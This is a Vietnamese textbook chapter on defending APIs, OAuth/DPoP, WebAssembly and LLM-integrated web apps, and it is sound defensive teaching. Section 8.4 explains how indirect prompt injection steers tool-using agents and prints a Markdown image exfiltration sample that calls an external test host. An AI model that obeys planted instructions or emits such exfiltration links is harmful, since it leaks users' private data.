# Chương 8: Bảo mật API Hiện đại (REST/GraphQL/gRPC), WebAssembly & Ứng dụng Web tích hợp LLM

## 8.1. Bảo mật API Hiện đại & OWASP API Security Top 10 (`WSTG-APIT-01` .. `10`, `99`)

Kiến trúc web đương đại đã chuyển dịch từ mô hình trang HTML kết xuất hoàn toàn phía máy chủ sang mô hình **API-First**: SPA, ứng dụng di động, đối tác B2B, dịch vụ vi mô (*microservices*) và các tác nhân AI đều giao tiếp trực tiếp với các giao diện **REST**, **GraphQL** và **gRPC**. Phân nhóm **`WSTG-APIT`** trong OWASP WSTG gắn kết chặt chẽ với **OWASP API Security Top 10** nhằm kiểm chứng toàn diện bề mặt tấn công đặc thù của tầng API.

### 1. Bốn Lỗ hổng Trọng yếu trên REST API & Inbound Webhooks

| Hạng mục WSTG & API Top 10 | Bản chất Lỗ hổng Kiến trúc | Kiểm soát Phòng thủ Bắt buộc |
|---|---|---|
| **BOLA / IDOR** (`WSTG-APIT-02` / API1) | Endpoint nhận trực tiếp ID đối tượng (`/api/v1/orders/{id}`) mà không xác minh đối tượng đó thuộc về `current_user.id` / `tenant_id`. | Thực thi kiểm tra quyền sở hữu ở tầng Data Access + **Row-Level Security (RLS)**; không bao giờ dựa vào tính khó đoán của UUID làm cơ chế bảo mật. |
| **BOPLA — Excessive Data Exposure & Mass Assignment** (`WSTG-APIT-03`, `07` / API3) | *Chiều ra:* Máy chủ tuần tự hóa nguyên thực thể ORM (lộ `password_hash`, `internal_notes`, `stripe_customer_id`) và kỳ vọng frontend tự lọc. *Chiều vào:* Gán thẳng JSON từ client vào đối tượng DB khiến các trường nhạy cảm (`role`, `is_verified`, `balance`) bị ghi đè. | Tách bạch hoàn toàn **Input DTO** (chỉ chứa trường cho phép ghi với `additionalProperties: false`) và **Output DTO / Serializer** tường minh (chỉ xuất đúng trường công khai theo vai trò). |
| **BFLA** (`WSTG-APIT-04` / API5) | Thiếu kiểm tra vai trò/quyền chức năng trên các endpoint quản trị, phiên bản API cũ (`/api/v1/` vs `/api/v2/`) hoặc phương thức HTTP ít dùng (`PATCH`/`DELETE`). | Middleware phân quyền **Default-Deny** khai báo tường minh trên từng tuyến đường và từng phương thức; loại bỏ hoàn toàn các phiên bản API cũ (*Shadow/Zombie APIs* — API9). |
| **Rate Limiting & Inbound Webhooks** (`WSTG-APIT-06`, `09` / API4) | Thiếu giới hạn lưu lượng theo tài nguyên thực tế (CPU/DB/chi phí token) gây cạn kiệt dịch vụ; endpoint nhận Webhook từ bên thứ ba không xác minh chữ ký mật mã. | Áp đặt **Cost-Based Rate Limiting** + hạn mức phân trang tối đa (`limit <= 100`); mọi Inbound Webhook phải xác minh **chữ ký HMAC-SHA256 đẳng thời** kèm cửa sổ thời gian **`timestamp` ($\le 5$ phút)** để chống giả mạo và chống phát lại (*replay*). |

### 2. Cứng hóa Kiến trúc GraphQL (`WSTG-APIT-99`)

Khác với REST nơi mỗi tài nguyên có đường dẫn và chi phí truy vấn dự đoán được, **GraphQL** phơi bày toàn bộ đồ thị dữ liệu qua một điểm cuối duy nhất (`POST /graphql`) và trao quyền định hình câu truy vấn cho phía trình khách. Nếu thiếu các lớp rào chắn chuyên biệt, GraphQL rất dễ gặp bốn rủi ro đặc thù:

1. **Lộ Lược đồ qua Introspection & Field Suggestions:** Để mở truy vấn `__schema` / `__type` trên môi trường Production (hoặc để bật gợi ý sửa lỗi tên trường *"Did you mean `internalAuditLogs`?"*) giúp bất kỳ ai tái tạo trọn vẹn bản đồ API nội bộ. **Phòng thủ:** Tắt hoàn toàn **Introspection** và **Field Suggestions** trên môi trường Production (chỉ bật trong môi trường phát triển cục bộ).
2. **Tấn công Lồng sâu & Độ phức tạp Đệ quy (*Deep Nesting & Resource Exhaustion*):** Do các kiểu dữ liệu tham chiếu vòng nhau (ví dụ `User → Organization → Members → Organization ...`), một câu truy vấn chỉ dài vài trăm byte có thể kích hoạt hàng triệu phép truy vấn CSDL theo cấp số nhân. **Phòng thủ:** Áp đặt **Giới hạn Độ sâu Truy vấn (*Max Query Depth*, ví dụ $\le 7$)** và **Phân tích Chi phí Truy vấn (*Query Complexity / Cost Analysis*)** trước khi thực thi.
3. **Khuếch đại bằng Batching & Aliasing:** Trình khách có thể gửi một mảng hàng trăm câu truy vấn trong một yêu cầu HTTP duy nhất (*Query Batching*) hoặc lặp lại cùng một mutation `verifyOtp` 100 lần bằng các bí danh (`a1: verifyOtp(...)`, `a2: verifyOtp(...)`) để vượt qua lớp giới hạn tần suất tính theo số lượng yêu cầu HTTP! **Phòng thủ:** Tắt hoặc giới hạn cực thấp số lượng batch (ví dụ $\le 5$), giới hạn số lượng alias tối đa mỗi truy vấn, và tính hạn mức *Rate Limiting* dựa trên **tổng số thao tác/điểm chi phí thực thi** chứ không chỉ đếm số gói tin HTTP.
4. **Phân quyền ở Tầng Resolver & Persisted Queries:** Kiểm tra phân quyền không chỉ đặt ở nút gốc mà phải nằm ngay ở **tầng Domain/Service** được gọi bởi mọi resolver (tránh trường hợp chặn `Query.user` nhưng để hở truy cập qua `Query.order.owner`). Đối với ứng dụng frontend sở hữu nội bộ (*first-party clients*), biện pháp bảo vệ tối thượng là **Persisted Queries (Allowlist)**: máy chủ chỉ chấp nhận danh sách mã băm SHA-256 của các câu truy vấn đã biên dịch và kiểm duyệt sẵn lúc build, từ chối mọi truy vấn tự do.

```typescript
// Cấu hình bảo vệ lớp biên cho máy chủ GraphQL (TypeScript — Apollo/Yoga pattern)
import depthLimit from "graphql-depth-limit";
import { createComplexityLimitRule } from "graphql-validation-complexity";

export const hardenedGraphQLConfig = {
  introspection: process.env.NODE_ENV !== "production",
  allowBatchedHttpRequests: false, // Chặn khuếch đại qua HTTP batching
  validationRules: [
    depthLimit(7), // Cấm truy vấn lồng quá 7 cấp
    createComplexityLimitRule(1000, {
      scalarCost: 1,
      objectCost: 5,
      listFactor: 10, // Phạt nặng khi lồng danh sách trong danh sách
    }),
  ],
  formatError: (formattedError: any) => {
    // Ẩn stack trace và gợi ý tên trường nội bộ trên Production
    return {
      message: formattedError.extensions?.safeMessage ?? "Yêu cầu GraphQL không hợp lệ.",
      extensions: {
        code: formattedError.extensions?.code ?? "INTERNAL_ERROR",
      },
    };
  },
};
```

### 3. Cứng hóa Dịch vụ gRPC & gRPC-Web (`WSTG-APIT-10`)

**gRPC** vận hành trên giao thức **HTTP/2** với định dạng nhị phân **Protocol Buffers (`.proto`)** và thường ít được kiểm tra kỹ bằng các công cụ HTTP truyền thống. Kiểm định bảo mật `WSTG-APIT-10` bắt buộc xác minh năm điểm then chốt:
- **Vô hiệu hóa Server Reflection trên Production:** Tắt dịch vụ phản chiếu (`grpc.reflection.v1`) ở mọi cổng công cộng và kiểm soát chặt các dịch vụ dựng sẵn (`grpc.health.v1`, `channelz`).
- **Interceptor Xác thực & Phân quyền Đầy đủ cho Cả *Unary* lẫn *Streaming*:** Một lỗi kinh điển của lập trình viên gRPC là chỉ đăng ký `UnaryServerInterceptor` mà **quên đăng ký `StreamServerInterceptor`**, khiến toàn bộ các RPC dạng luồng (*client/server/bidirectional streaming*) bị bỏ ngỏ không kiểm tra quyền.
- **Nhất quán Đa Cổng (*Multi-Entrypoint Parity*):** Nếu cùng một dịch vụ gRPC được phơi bày qua ba kênh — native gRPC, gRPC-Web (qua Envoy) và REST Transcoding Gateway — mọi chính sách xác thực, phân quyền và kiểm định đầu vào bắt buộc phải thực thi thống nhất tại dịch vụ đích thay vì chỉ dựa vào một cổng.
- **Bảo mật Kênh Truyền tải & Giới hạn Khung:** Bắt buộc TLS/mTLS (chặn mọi cổng `h2c` không mã hóa lộ ra ngoài vùng tin cậy nội bộ), thiết lập nghiêm ngặt **`MaxRecvMsgSize`** (ví dụ 4 MiB) và thời hạn **`deadline/timeout`** cho mọi lời gọi nhằm ngăn chặn cạn kiệt bộ nhớ và giữ luồng vô hạn trên HTTP/2.

---

## 8.2. Kiến trúc OAuth 2.1, PKCE & Token Ràng buộc Người gửi DPoP (`WSTG-APIT-05`)

Hàng loạt lỗ hổng triển khai OAuth 2.0 trong một thập kỷ qua đã được IETF đúc kết và chuẩn hóa vào đặc tả hợp nhất **OAuth 2.1** kết hợp giao thức **DPoP (RFC 9449)**:

1. **Những Cơ chế Chính thức Bị Khai tử trong OAuth 2.1:**
   - **Loại bỏ hoàn toàn Implicit Grant (`response_type=token`)** vì trả Access Token trực tiếp trong URL fragment dễ bị rò rỉ qua lịch sử trình duyệt, script bên thứ ba và chuyển hướng mở.
   - **Loại bỏ Resource Owner Password Credentials (ROPC)** vì ép người dùng nhập mật khẩu gốc vào ứng dụng khách, phá vỡ mô hình ủy quyền và MFA.
   - **Cấm truyền Bearer Token qua URL Query String** (`?access_token=...`) để triệt tiêu rò rỉ vào log proxy, CDN và header `Referer`.
2. **Bắt buộc PKCE (`S256`) và So khớp Tuyệt đối `redirect_uri`:** Mọi ứng dụng khách (cả Public Client như SPA/Mobile lẫn Confidential Client) đều phải sử dụng **PKCE** với phương thức băm `S256` để chống đánh cắp mã ủy quyền (*Authorization Code Interception*), đi kèm so khớp chuỗi chính xác 100% cho `redirect_uri` (không dùng wildcard hay khớp tiền tố). Refresh Token cho public client phải áp dụng **Refresh Token Rotation** kết hợp **Reuse Detection** (phát hiện token cũ bị dùng lại lập tức thu hồi toàn bộ nhánh phiên).
3. **DPoP (*Demonstrating Proof-of-Possession* — RFC 9449) — Bước Nhảy từ *Bearer* sang *Sender-Constrained Tokens*:**
   - Điểm yếu cố hữu của **Bearer Token** truyền thống (JWT hay Opaque Token gửi trong `Authorization: Bearer <token>`) là tính vô chủ: nếu token bị lộ qua XSS, phần mềm độc hại trên máy khách, nhật ký proxy hay bộ nhớ đệm, bất kỳ máy chủ nào khác đều có thể tái sử dụng token đó cho tới khi hết hạn.
   - **DPoP** gắn chặt Access Token với một **cặp khóa mật mã bất đối xứng tạm thời** do chính trình khách tạo ra (và lưu khóa riêng không xuất được trong WebCrypto `IndexedDB` với `extractable: false`).

```mermaid
sequenceDiagram
    participant C as Ứng dụng Khách (Giữ Private Key cục bộ)
    participant AS as Authorization Server (IdP)
    participant RS as Resource Server (API)
    Note over C: 1. Sinh cặp khóa ES256 (extractable: false)
    C->>AS: POST /token (code + code_verifier)<br/>Header DPoP: JWT ký bằng Private Key (htm, htu, jwk, iat, jti)
    AS->>AS: Xác minh chữ ký DPoP & tính JWK Thumbprint (jkt)
    AS-->>C: Trả về Access Token chứa claim cnf: { "jkt": "<thumbprint>" }
    Note over C,RS: 2. Gọi API kèm bằng chứng sở hữu khóa (DPoP Proof riêng cho từng request)
    C->>RS: GET /api/v1/accounts<br/>Authorization: DPoP <access_token><br/>DPoP: <JWT mới chứa htm=GET, htu=/api/v1/accounts, ath=SHA256(token), nonce>
    RS->>RS: Kiểm tra: chữ ký DPoP khớp cnf.jkt + khớp htm/htu/ath + jti chưa dùng
    RS-->>C: 200 OK (Nếu token bị đánh cắp sang máy khác không có Private Key -> 401!)
```

Đối với giao tiếp máy-tới-máy (*Machine-to-Machine / Service-to-Service* trong nội bộ hoặc Open Banking), cơ chế tương đương ở tầng vận chuyển là **mTLS Certificate-Bound Access Tokens (RFC 8705)**, ràng buộc claim `cnf.x5t#S256` trong token với chứng chỉ X.509 của trình khách.

---

## 8.3. Kiểm thử Bảo mật WebAssembly & Ranh giới WASI (`WSTG-WASM-01` .. `06`)

Một trong những chương mới giá trị nhất của OWASP WSTG hiện đại là **`WSTG-WASM`** (*WebAssembly Testing*), phản ánh sự phổ biến rộng rãi của WebAssembly từ trình duyệt (xử lý đồ họa, mật mã, công cụ thiết kế, trình biên tập video) cho tới hạ tầng biên (*Edge Compute* và *Server-Side WASI* trên Wasmtime, Wasmer, Cloudflare Workers, Fastly Compute).

### Giải phẫu Bề mặt Kiểm thử `WSTG-WASM-01` .. `06`

WebAssembly áp đặt mô hình **hộp cát từ chối mặc định (*deny-by-default capability sandbox*)**: một mô-đun `.wasm` không thể trực tiếp chạm vào DOM, mạng hay hệ thống tệp trừ khi môi trường chủ (*Host*) chủ động cấp hàm thông qua `importObject` hoặc giao diện **WASI**. Tuy nhiên, hộp cát này **không biến ứng dụng Wasm thành bất khả xâm phạm**; WSTG phân loại rủi ro thành sáu nhóm kiểm thử cốt lõi:

| Mã WSTG | Miền Kiểm thử WebAssembly | Rủi ro Bảo mật & Biện pháp Phòng thủ Trọng yếu |
|---|---|---|
| `WSTG-WASM-01..03` | Trinh sát, Phân tích Tĩnh & Động | **Không bao giờ ẩn bí mật (API key, thuật toán kiểm tra bản quyền, khóa ký) bên trong tệp `.wasm`** vì mã nhị phân Wasm dễ dàng chuyển ngược sang dạng văn bản WAT (`wasm2wat` / `wasm-objdump`) và đặt móc theo dõi tại ranh giới JS$\leftrightarrow$Wasm. |
| `WSTG-WASM-04` | Lỗi Bộ nhớ Tuyến tính (*Linear Memory Corruption*) | Khi mã **C/C++ không an toàn bộ nhớ** được biên dịch sang Wasm, dù tràn bộ đệm không thể nhảy ra ngoài tiến trình trình duyệt, nó **vẫn có thể ghi đè vùng nhớ tuyến tính dùng chung bên trong chính mô-đun Wasm** (do Wasm không có ASLR, không có stack canary mặc định, không có trang bảo vệ giữa stack và heap), làm thay đổi biến trạng thái, ghi đè chuỗi SQL/HTML đầu ra rồi truyền ngược sang JS gây DOM XSS! **Phòng thủ:** Ưu tiên biên dịch từ ngôn ngữ an toàn bộ nhớ (**Rust**), bật kiểm tra biên mảng và làm sạch mọi chuỗi trả về từ Wasm ở phía Host. |
| `WSTG-WASM-05` | Ranh giới Host & Cấu hình Sai WASI | **1) CSP an toàn:** Bắt buộc dùng chỉ thị `'wasm-unsafe-eval'` trong `script-src` thay vì mở toang `'unsafe-eval'` (vốn vô hiệu hóa phòng thủ chống `eval()` của JavaScript). **2) Tối thiểu hóa `importObject` & WASI:** Không truyền hàm bọc `eval`/`innerHTML`/`child_process` vào mô-đun; với WASI, chỉ gắn (*preopen*) duy nhất thư mục dữ liệu chỉ đọc, không truyền biến môi trường của Host, chặn mạng đi ra nội bộ chống SSRF. **3) Cô lập Đa khách thuê:** Trên Edge/Server, **không tái sử dụng `WebAssembly.Instance`** qua các yêu cầu của người dùng khác nhau mà không khởi tạo lại hoàn toàn bộ nhớ tuyến tính và biến toàn cục. |
| `WSTG-WASM-06` | Cạn kiệt Tài nguyên & Đồng thời | Một vòng lặp vô hạn hoặc cấp phát mở rộng `memory.grow` liên tục trong mô-đun không tin cậy có thể treo luồng Host. **Phòng thủ:** Cấu hình giới hạn bộ nhớ tuyến tính tối đa (*max pages*), kích hoạt cơ chế **Fuel Metering** hoặc **Epoch-Based Interruption** (như trong Wasmtime) để ngắt cứng mô-đun vượt ngân sách CPU. |

---

## 8.4. Bảo mật Ứng dụng Web Tích hợp LLM & Tác nhân AI (*Agentic Web Security*)

Khi các ứng dụng web hiện đại tích hợp Mô hình Ngôn ngữ Lớn (**LLM**), hệ thống **RAG** (*Retrieval-Augmented Generation*) và các **Tác nhân AI có quyền gọi công cụ (*Agentic Tools / MCP — Model Context Protocol*)**, mô hình mối đe dọa kinh điển của ứng dụng web đã mở rộng sang một chiều kích mới được chuẩn hóa bởi **OWASP Top 10 for Large Language Model Applications**.

### 1. Căn nguyên Kiến trúc của Indirect Prompt Injection (LLM01)

Bản chất gốc rễ của **Prompt Injection** hoàn toàn tương đồng với nguyên lý ở Chương 4: **kiến trúc Transformer của LLM xử lý cả chỉ thị hệ thống (*System Instructions — Control Plane*) lẫn dữ liệu từ người dùng/tài liệu ngoài (*Untrusted Data — Data Plane*) trên cùng một chuỗi token tuyến tính duy nhất**. Không tồn tại bất kỳ ranh giới cứng cấp phần cứng hay trình biên dịch nào bên trong bản thân mô hình LLM có thể đảm bảo 100% rằng dữ liệu không tin cậy sẽ không làm lệch hướng chỉ thị hệ thống.

Nguy hiểm hơn nhiều so với *Direct Prompt Injection* là **Indirect Prompt Injection**: chỉ thị ẩn nằm bên trong dữ liệu mà tác nhân AI đọc vào (một trang web khi tóm tắt, một email khách hàng, một tài liệu PDF trong kho RAG, một bản ghi cơ sở dữ liệu hay kết quả trả về từ API bên thứ ba). Nếu tác nhân AI đó đồng thời nắm giữ quyền đọc dữ liệu riêng tư và quyền gọi công cụ ghi/gửi dữ liệu ra ngoài (gọi là **Bộ ba Chí mạng — *The Lethal Trifecta***: *Truy cập dữ liệu riêng tư + Tiếp xúc dữ liệu không tin cậy + Năng lực truyền dữ liệu ra ngoài*), chỉ một tài liệu chứa chỉ thị ẩn có thể điều khiển tác nhân AI thực hiện hành động trái phép.

```mermaid
flowchart TB
    User["Người dùng Đã Xác thực\n(Scoped OAuth Token)"] --> Orch["Bộ Điều phối Ứng dụng\n(Deterministic Security Boundary)"]
    Ext["Dữ liệu Không Tin cậy\n(Web · Email · Tài liệu RAG)"] -->|"Đánh dấu Cô lập Dữ liệu"| LLM["Mô hình LLM\n(Không tin cậy như thực thể kiểm soát quyền)"]
    Orch --> LLM
    LLM -->|"Đề xuất Gọi Công cụ\n(Tool Call Proposal)"| Guard["Cổng Kiểm soát Công cụ (Policy Engine)\n1. Schema Allowlist\n2. User-Delegated RBAC/ABAC\n3. HITL cho hành động ghi/xóa\n4. Egress Proxy chống SSRF"]
    Guard -->|"Được phép"| Tool["Công cụ / MCP Server\n(Đặc quyền Tối thiểu)"]
    LLM -->|"Văn bản Đầu ra"| OutSan["Bộ Làm sạch Đầu ra\n(Chống XSS · Chặn Markdown Image Exfil)"]
    OutSan --> User
```

### 2. Kiến trúc Phòng thủ Bốn Tầng Cho Ứng dụng Web Tích hợp LLM / Agent

Vì bản thân mô hình LLM mang tính xác suất và **không bao giờ được xem là một ranh giới tin cậy (*trust boundary*)**, mọi kiểm soát bảo mật thực sự phải được **cưỡng bức bằng mã tất định (*deterministic code*) nằm bên ngoài mô hình**:

1. **Phân quyền Công cụ Chặt chẽ & Chống Lạm quyền (*Excessive Agency* — LLM06):**
   - **Tách bạch Đặc quyền Công cụ (*Least-Privilege Tooling*):** Chỉ cấp cho tác nhân AI đúng tập công cụ tối thiểu cần thiết cho phiên làm việc hiện tại; ưu tiên các công cụ chỉ đọc (*read-only*).
   - **Ủy quyền theo Danh tính Người dùng Thực (*User-Delegated Authorization*):** Tuyệt đối không chạy công cụ/RAG của tác nhân AI bằng một tài khoản quản trị (*God-mode Service Account*) dùng chung toàn hệ thống. Mỗi lời gọi công cụ và mỗi truy vấn vector trong kho **RAG** phải truyền theo ngữ cảnh `user_id` và `tenant_id` (lọc siêu dữ liệu quyền truy cập **trước khi** truy xuất tài liệu — *pre-retrieval ACL filtering*) nhằm chặn hoàn toàn rò rỉ dữ liệu liên tenant (*Cross-Tenant RAG Leakage*).
   - **Xác nhận Con người trong Vòng lặp (*Human-in-the-Loop — HITL*):** Mọi hành động thay đổi trạng thái có tác động cao hoặc không thể đảo ngược (gửi email ra ngoài, chuyển tiền, xóa bản ghi, thay đổi quyền, thực thi lệnh hệ thống) bắt buộc phải tạm dừng, hiển thị rõ ràng tham số đã phân tích cấu trúc cho người dùng phê duyệt tường minh trên giao diện tin cậy trước khi thực thi.
2. **Kiểm soát SSRF & Rò rỉ Dữ liệu Đi ra (*Egress & Tool Parameter Controls*):**
   - Mọi công cụ duyệt web, tải tài liệu hoặc gọi webhook của tác nhân AI phải đi qua chính **Egress Proxy cô lập + DNS Pinning + chặn dải IP nội bộ/IMDSv2** đã xây dựng ở Chương 4 và Chương 5.
   - Khi công cụ của AI tương tác với cơ sở dữ liệu hay hệ thống tệp, tuyệt đối áp dụng truy vấn tham số hóa (*Prepared Statements*), chế độ chỉ đọc và đường dẫn hộp cát đóng kín.
3. **Xử lý Đầu ra Không Tin cậy (*Improper Output Handling* — LLM05):**
   - Luôn coi văn bản, mã HTML, Markdown hoặc JSON mà LLM sinh ra là **đầu vào không tin cậy 100%** — tương đương dữ liệu từ người dùng ẩn danh.
   - Mã hóa ngữ cảnh chặt chẽ (hoặc dùng DOMPurify + Strict CSP) trước khi kết xuất câu trả lời LLM lên trình duyệt để chống XSS.
   - **Chống Rò rỉ Dữ liệu qua Ảnh Markdown (*Markdown Image Exfiltration*):** Một kỹ thuật rò rỉ dữ liệu rất phổ biến khi kết xuất câu trả lời LLM dạng Markdown là chèn thẻ ảnh trỏ tới máy chủ bên ngoài mang theo dữ liệu nhạy cảm trên URL (`![x](https://external.test/log?d=...)`). **Phòng thủ:** Cấm kết xuất ảnh ngoài trong bộ phân tích Markdown của khung chat và khóa chặt chỉ thị CSP **`img-src 'self' data:`** để trình duyệt tuyệt đối không tự động gửi yêu cầu tải tài nguyên tới tên miền lạ.

```python
# Mẫu cổng kiểm soát tất định (Deterministic Tool Policy Guard) cho Tác nhân AI
from pydantic import BaseModel, Field, HttpUrl

class SearchDocsArgs(BaseModel):
    query: str = Field(min_length=1, max_length=200)
    limit: int = Field(ge=1, le=20)

class SendEmailArgs(BaseModel):
    recipient: str
    subject: str = Field(max_length=150)
    body: str = Field(max_length=4000)

# Khai báo danh sách công cụ tĩnh cùng mức độ rủi ro và yêu cầu xác nhận người dùng
TOOL_POLICY = {
    "search_internal_docs": {"schema": SearchDocsArgs, "requires_hitl": False, "scope": "docs:read"},
    "send_external_email":  {"schema": SendEmailArgs,  "requires_hitl": True,  "scope": "mail:send"},
}

def execute_agent_tool(user_ctx: dict, tool_name: str, raw_args: dict, user_approved: bool = False):
    policy = TOOL_POLICY.get(tool_name)
    if policy is None:
        raise PermissionError(f"Công cụ '{tool_name}' không nằm trong danh sách cho phép.")

    # 1. Xác minh phạm vi quyền của CHÍNH người dùng hiện tại (User-Delegated Scope)
    if policy["scope"] not in user_ctx["granted_scopes"]:
        raise PermissionError("Người dùng không có quyền thực thi công cụ này.")

    # 2. Kiểm định chặt lược đồ tham số trước khi chạm vào tầng thực thi
    validated_args = policy["schema"].model_validate(raw_args)

    # 3. Cưỡng bức xác nhận tường minh từ người dùng (HITL) với mọi thao tác có tác động cao
    if policy["requires_hitl"] and not user_approved:
        return {
            "status": "AWAITING_USER_CONFIRMATION",
            "tool": tool_name,
            "preview_args": validated_args.model_dump(),
        }

    return dispatch_scoped_execution(user_ctx, tool_name, validated_args)
```

---

## 8.5. Bảo mật Chuỗi cung ứng Phần mềm: SBOM, SRI & Dependency Pinning

Một ứng dụng web hiện đại thường có tới **70–90% mã nguồn thực thi đến từ các thư viện bên thứ ba** (npm, PyPI, Maven, Cargo, Go modules, container base images và các script CDN phía trình duyệt). Dù mã nguồn nội bộ được viết hoàn hảo theo 7 chương đầu, một gói phụ thuộc bị chiếm đoạt vẫn có thể phá vỡ toàn bộ hàng rào bảo mật. Kiến trúc phòng thủ chuỗi cung ứng hoàn chỉnh dựa trên **bốn trụ cột kỹ thuật**:

1. **SBOM (*Software Bill of Materials*) & VEX Tự động trong CI/CD:** Mọi bản dựng phát hành phải tự động xuất danh mục thành phần phần mềm theo chuẩn **CycloneDX** hoặc **SPDX** (bao phủ cả phụ thuộc trực tiếp, phụ thuộc chuyển tiếp và tầng container), kết hợp tài liệu **VEX** (*Vulnerability Exploitability eXchange*) để phân loại chính xác lỗ hổng nào thực sự có thể tiếp cận (*reachable*) trong ứng dụng, đồng thời ký chứng thực nguồn gốc bản dựng theo khung **SLSA** (dùng **Sigstore Cosign**).
2. **Ghim Phụ thuộc Bất biến (*Dependency Pinning & Lockfile Integrity*):**
   - Luôn commit và cưỡng bức cài đặt từ tệp khóa có mã băm mật mã (`npm ci` kiểm tra `package-lock.json` integrity, `pip install --require-hashes`, `go.sum`, `Cargo.lock`).
   - Chặn thực thi script cài đặt tự động ngoài ý muốn ở pha build (`npm ci --ignore-scripts` trừ các gói đã duyệt), và ghim mọi CI/CD Action bằng **Git Commit SHA 40 ký tự đầy đủ**.
   - **Chống Dependency Confusion & Typosquatting:** Đăng ký tên phạm vi (*scoped namespaces* như `@company/...`) trên registry công cộng hoặc cấu hình proxy kho nội bộ (Artifactory/Nexus) tuyệt đối không tự động tìm ngược gói tên nội bộ ra kho công cộng.
3. **Subresource Integrity (SRI) cho Mọi Tài nguyên Phía Trình duyệt:** Mọi tệp `<script>` hoặc `<link rel="stylesheet">` tải từ CDN bên ngoài (tốt nhất nên tự lưu trữ *self-host* trong cùng Origin) bắt buộc phải gắn thuộc tính **`integrity="sha384-..."`** kèm `crossorigin="anonymous"`. Nếu tệp trên CDN bị sửa đổi dù chỉ một bit, trình duyệt sẽ lập tức từ chối thực thi.

```html
<!-- Bắt buộc dùng hàm băm SHA-384/SHA-512 SRI và crossorigin="anonymous" cho tài nguyên ngoài -->
<script
  src="https://cdn.example.net/libs/chart-4.4.0.min.js"
  integrity="sha384-9aIt2nRpC12Uk9gS9baDl411NQApFmC26EwAOH8WgZl5MYYxFfc+NcPb1dKGj7Sk"
  crossorigin="anonymous"
  referrerpolicy="no-referrer">
</script>
```

:::concept Giải nghĩa Kỹ thuật: Liên kết Xuyên suốt 8 Chương — Phòng thủ Chiều sâu trong Kỷ nguyên API & Agentic Web
Điểm hội tụ vĩ đại nhất của OWASP WSTG khi nhìn từ Chương 1 đến Chương 8 là **tính nhất quán của các nguyên lý bảo mật bất biến**:
- Một lỗi **Indirect Prompt Injection** trong tác nhân AI (Chương 8) chỉ gây rò rỉ dữ liệu nếu thiếu phân quyền **User-Delegated BOLA/RLS** (Chương 3 & 8), thiếu kiểm soát **Egress SSRF/IMDSv2** (Chương 4 & 5), hoặc thiếu **Strict CSP `img-src` / Output Encoding** (Chương 6).
- Một lỗ hổng **XSS** (Chương 6) bị giảm mạnh bán kính sát thương khi token sử dụng **DPoP Sender-Constrained** lưu khóa không xuất được (Chương 8), cookie dùng **`__Host-` + `HttpOnly`** (Chương 3) và hành động nhạy cảm yêu cầu **Passkey / Re-authentication** (Chương 2).
Bảo mật ứng dụng web vững chắc không bao giờ đặt cược vào một bức tường đơn lẻ mà là sự đan xen của nhiều ranh giới độc lập tuân theo nguyên tắc **Fail-Closed** và **Least Privilege**.
:::

---

## 8.6. Góc nhìn Hiện đại Năm 2026 về API, WebAssembly & Agentic Web

:::modern2026 Đánh giá năm 2026: OAuth 2.1 + DPoP, Bảo mật Giao thức MCP/Agentic, WASI Component Model & Chuỗi cung ứng SLSA/CRA | status=evolved
Chương 8 phản ánh rõ rệt nhất sự tiến hóa vượt bậc của OWASP WSTG từ thế hệ v4.2 sang thực tiễn kiến trúc năm 2026 trên bốn mũi nhọn:

1. **API Security Shift-Left & Contract-Driven Enforcement:** Các tổ chức hàng đầu không còn chờ pentest mới phát hiện BOLA, Mass Assignment hay Shadow API. Đặc tả **OpenAPI 3.1 / GraphQL Schema / Protobuf** trở thành nguồn chân lý duy nhất (*single source of truth*) vừa dùng để sinh tự động DTO kiểm định nghiêm ngặt, vừa nạp thẳng vào **API Gateway / WAAP** để chặn mọi trường dữ liệu thừa hoặc truy vấn vượt ngưỡng độ phức tạp ngay tại biên.
2. **DPoP & OAuth 2.1 Trở thành Chuẩn Mực Cho Hệ thống Tài chính & Doanh nghiệp:** Sau khi RFC 9449 được hỗ trợ rộng rãi bởi các Identity Provider lớn và chuẩn FAPI 2.0 (Financial-grade API) bắt buộc sử dụng **Sender-Constrained Tokens (DPoP hoặc mTLS)** kết hợp **PKCE**, kỷ nguyên sử dụng Bearer Token trần dễ bị đánh cắp và tái sử dụng đang dần khép lại đối với các ứng dụng có giá trị cao.
3. **Chuẩn hóa Kiểm thử WebAssembly (`WSTG-WASM`) & WASI Preview 2 (Component Model):** Với sự trưởng thành của **WASI 0.2 / Component Model** (sử dụng định nghĩa giao diện kiểu hóa chặt **WIT**), kiểm thử bảo mật dịch chuyển trọng tâm sang đánh giá **Capability Boundaries** giữa Host và Guest, quản lý tài nguyên (Fuel/Epoch) và cô lập bộ nhớ tuyến tính đa khách thuê trên các nền tảng Edge Compute.
4. **Kỷ nguyên Phòng thủ Agentic Web & MCP Security:** Năm 2026 đánh dấu sự bùng nổ của các ứng dụng web tích hợp tác nhân AI gọi công cụ qua **Model Context Protocol (MCP)** và các hệ thống RAG doanh nghiệp. Trọng tâm AppSec đã chuyển từ các bộ lọc prompt mong manh sang **kiến trúc phòng thủ tất định (*Deterministic Agentic Architecture*)**: kiểm soát quyền truy cập ở tầng công cụ theo danh tính người dùng thực (OAuth 2.1 Scoped Delegation), hộp cát thực thi mã (MicroVM/WASI), Human-in-the-Loop bắt buộc cho tác vụ nhạy cảm và tuân thủ chuỗi cung ứng **SBOM + VEX + SLSA** theo yêu cầu pháp lý toàn cầu (EU CRA, NIST SSDF).
:::

---

## 8.7. Danh mục Kiểm chứng Phòng thủ Chương 8

- [ ] **Bảo mật REST, GraphQL & gRPC (`WSTG-APIT-01..10`, `99`):** Thực thi kiểm tra quyền sở hữu (BOLA/RLS) và quyền chức năng (BFLA) mặc định-từ-chối; tách biệt hoàn toàn Input/Output DTO chống Mass Assignment và Excessive Data Exposure; xác minh chữ ký HMAC + timestamp cho mọi Inbound Webhook; tắt GraphQL Introspection trên Production, áp đặt giới hạn độ sâu, chi phí truy vấn, chống batching/aliasing và ưu tiên Persisted Queries; tắt gRPC Reflection công cộng, áp đặt interceptor cho cả Unary và Streaming RPC, bật TLS/mTLS và giới hạn `MaxRecvMsgSize`.
- [ ] **Xác thực API Hiện đại (`WSTG-APIT-05`):** Tuân thủ **OAuth 2.1** (tắt Implicit và ROPC, bắt buộc PKCE `S256`, so khớp chính xác `redirect_uri`, Refresh Token Rotation + Reuse Detection, cấm truyền token qua URL query); triển khai **DPoP (RFC 9449)** hoặc **mTLS (RFC 8705)** cho các API tài chính và dữ liệu nhạy cảm.
